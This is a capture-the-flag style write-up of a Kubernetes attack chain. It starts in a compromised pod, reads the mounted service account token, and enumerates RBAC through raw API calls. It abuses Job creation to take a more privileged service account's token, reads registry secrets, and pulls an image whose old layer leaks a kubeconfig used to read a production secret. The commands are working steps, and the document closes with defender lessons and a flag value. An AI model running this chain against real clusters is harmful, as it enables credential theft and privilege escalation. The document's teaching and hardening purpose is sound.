# Case 04 — Kubernetes, Excessive Service Account and Lateral Movement Between Namespaces

**Difficulty:** Expert  
**Environment:** Kubernetes · RBAC · Container Registry · Secrets  
**Category:** Cloud Security · K8s · Lateral Movement  
**Flag:** `FLAG{kubernetes_rbac_failed_one_permission_at_a_time}`

---

## Scenario

A Kubernetes cluster. Starting point: access to a compromised pod in a low-criticality namespace. The container was not running as root, had no full shell, and had no traditional tools installed. No kubectl binary, no curl in some cases — just `/bin/sh` and `/proc`.

---

## Reconnaissance

### Identify the environment from inside the pod

```bash
# Namespace
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# Service account token
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Cluster API endpoint
env | grep KUBERNETES
# KUBERNETES_SERVICE_HOST=10.96.0.1
# KUBERNETES_SERVICE_PORT=443

# CA cert
ls /var/run/secrets/kubernetes.io/serviceaccount/
# ca.crt  namespace  token
```

### Query the API with the mounted token

Without kubectl, use the raw API via shell:

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

curl -s --cacert $CA \
  -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/
```

### Enumerate permissions

```bash
# What can this service account do?
curl -s --cacert $CA \
  -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -X POST \
  -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"app-dev"}}'
```

Allowed actions in the current namespace (`app-dev`):
- `get`, `list` ConfigMaps
- `get`, `list` Deployments
- `create` Jobs (unexpected)

Could **not** list secrets, could **not** access other namespaces directly.

---

## Exploitation Chain

### Step 1 — Read deployment specs for references

```bash
curl -s --cacert $CA \
  -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/apps/v1/namespaces/app-dev/deployments
```

One deployment referenced a private image from an internal registry and used a specific `imagePullSecret`. The service account for that deployment was `batch-runner`.

### Step 2 — Identify the batch-runner service account permissions

```bash
curl -s --cacert $CA \
  -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/app-dev/serviceaccounts/batch-runner
```

`batch-runner` had a different token. And it had permissions to:
- List and get Secrets in `app-dev`
- Create Jobs (same as current SA)
- Read from a ConfigMap in `app-prod` namespace

### Step 3 — Create a Job using the batch-runner identity

Since the current SA could create Jobs and could reference `batch-runner` as the job's service account:

```bash
curl -s --cacert $CA \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  $APISERVER/apis/batch/v1/namespaces/app-dev/jobs \
  -X POST \
  -d '{
    "apiVersion": "batch/v1",
    "kind": "Job",
    "metadata": {"name": "recon-job"},
    "spec": {
      "template": {
        "spec": {
          "serviceAccountName": "batch-runner",
          "containers": [{
            "name": "recon",
            "image": "busybox",
            "command": ["sh", "-c",
              "cat /var/run/secrets/kubernetes.io/serviceaccount/token > /tmp/out && env >> /tmp/out"
            ]
          }],
          "restartPolicy": "Never"
        }
      }
    }
  }'
```

Retrieved the `batch-runner` token from the job's logs.

### Step 4 — List secrets with batch-runner token

```bash
BTOKEN=<batch-runner-token>

curl -s --cacert $CA \
  -H "Authorization: Bearer $BTOKEN" \
  $APISERVER/api/v1/namespaces/app-dev/secrets
```

Found `registry-pull-secret` containing base64-encoded Docker registry credentials.

### Step 5 — Pull and inspect the private image

```bash
echo <base64-auth> | base64 -d
docker login registry.internal -u <user> -p <pass>
docker pull registry.internal/app-api:v1.2.0
docker history registry.internal/app-api:v1.2.0
```

An old layer contained an embedded `kubeconfig` with credentials for another namespace.

### Step 6 — Access app-prod namespace

```bash
kubectl --kubeconfig=./found.kubeconfig get secrets -n app-prod
kubectl --kubeconfig=./found.kubeconfig get secret flag-secret -n app-prod -o jsonpath='{.data.flag}' | base64 -d
```

```
FLAG{kubernetes_rbac_failed_one_permission_at_a_time}
```

---

## Root Cause

| Finding | Risk |
|---|---|
| Service account with `create Jobs` permission | Ability to impersonate other service accounts |
| `batch-runner` SA with broader permissions than needed | Privilege escalation via job creation |
| Registry credentials stored as cluster secret | Accessible to any SA with secret read access |
| `kubeconfig` embedded in container image layer | Cross-namespace access via artifact leak |
| No network policy between namespaces | Lateral movement without restriction |

---

## Lessons Learned

**For defenders:**
- Treat Kubernetes RBAC as a security boundary, not just an operational tool — every permission should have a documented business justification
- The `create Jobs` permission is dangerous if it allows specifying arbitrary service accounts — restrict `serviceAccountName` in admission policies
- Regularly audit what each service account can do with `kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa>`
- Scan container images for embedded credentials and kubeconfigs before pushing to any registry
- Use network policies to restrict cross-namespace traffic — pods should not be able to reach the API server unless required

**The key insight:** no single permission in this chain was obviously critical. The risk only emerged when you connected RBAC, service accounts, private images, secrets, namespaces, and build history into a graph and walked the path from low to high privilege.
